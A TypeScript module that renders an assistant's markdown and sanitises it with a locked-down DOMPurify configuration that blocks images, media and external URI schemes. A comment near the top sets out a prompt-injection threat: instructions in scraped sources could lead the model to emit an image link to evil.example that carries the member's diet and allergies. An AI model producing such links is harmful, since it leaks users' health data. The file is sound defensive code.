/**
 * Model-written markdown, turned into HTML that is safe to put on the page.
 *
 * The assistant writes in markdown — tables of candidate sources, headed
 * sections, links — and showing that raw is showing somebody pipes and
 * asterisks where a table was meant. So it is rendered; and because the text
 * comes from a model, it is sanitised before it ever reaches `v-html`.
 * `marked` for the rendering, DOMPurify for the sanitising, which is the same
 * pairing FoodChat already uses on the same class of content.
 */
import DOMPurify from 'dompurify'
import { marked } from 'marked'

/*
 * One sanitiser for every piece of model- or backend-written HTML.
 *
 * DOMPurify's defaults keep `<img src="https://any-host/…">`. A model answer
 * is written with the member's allergies, conditions and household in its
 * context, and the sources it reads (scraped recipes, article abstracts,
 * imported guides) can carry instructions. One `![](https://evil.example/
 * ?d=<diet+allergies>)` in an answer and the browser sends it the moment the
 * answer renders, no click needed. So, on top of DOMPurify:
 *
 * - no images, media, frames, SVG/MathML, forms or style: an image becomes
 *   its alt text;
 * - links only to http(s), mailto, our own paths and in-page anchors;
 * - a link off our site opens in a new tab with `noopener noreferrer
 *   nofollow`: the opened page gets no handle on ours and no referrer.
 *
 * A dedicated DOMPurify instance, so these hooks never touch other callers.
 */
const MODEL_HTML_CONFIG = {
  FORBID_TAGS: [
    'img', 'picture', 'source', 'video', 'audio', 'track', 'iframe', 'frame', 'frameset',
    'object', 'embed', 'svg', 'math', 'form', 'input', 'button', 'textarea', 'select',
    'style', 'link', 'meta', 'base'
  ],
  FORBID_ATTR: ['style', 'srcset', 'background', 'poster', 'formaction', 'ping'],
  // `/\host` is excluded with `//host`: browsers read both as another host.
  ALLOWED_URI_REGEXP: /^(?:https?:|mailto:|\/(?![/\\])|#)/i
}

let purifier: ReturnType<typeof DOMPurify> | null = null

function getPurifier() {
  if (purifier) return purifier
  const instance = DOMPurify(window)

  instance.addHook('uponSanitizeElement', (node, data) => {
    if (data.tagName !== 'img') return
    const alt = (node as Element).getAttribute?.('alt')?.trim()
    const doc = node.ownerDocument
    if (alt && doc && node.parentNode) {
      node.parentNode.insertBefore(doc.createTextNode(alt), node)
    }
  })

  instance.addHook('afterSanitizeAttributes', (node) => {
    if (node.tagName !== 'A') return
    const href = node.getAttribute('href')
    if (!href) return
    let external = false
    try {
      external = new URL(href, window.location.href).origin !== window.location.origin
    } catch {
      external = true
    }
    if (external) {
      node.setAttribute('target', '_blank')
      node.setAttribute('rel', 'noopener noreferrer nofollow')
    } else {
      node.removeAttribute('target')
    }
  })

  purifier = instance
  return instance
}

/**
 * Sanitise HTML that a model or a backend wrote (rendered markdown, as a
 * rule). Never returns unsanitised input: without a DOM there is nothing to
 * sanitise with, so the answer is empty rather than the raw string, which is
 * what DOMPurify itself would hand back.
 */
export function sanitizeModelHtml(html: string): string {
  if (!html || typeof window === 'undefined') return ''
  return getPurifier().sanitize(html, MODEL_HTML_CONFIG) as string
}

export function renderMarkdown(text: string): string {
  if (!text) return ''
  const html = sanitizeModelHtml(marked(text, { breaks: true, gfm: true }) as string)
  // Each table gets its own scroll container. A comparison of eight sources
  // is wider than any column it is shown in, and without this the page
  // itself scrolls sideways — which moves everything else too.
  return html
    .replace(/<table>/g, '<div class="table-scroll"><table>')
    .replace(/<\/table>/g, '</table></div>')
}
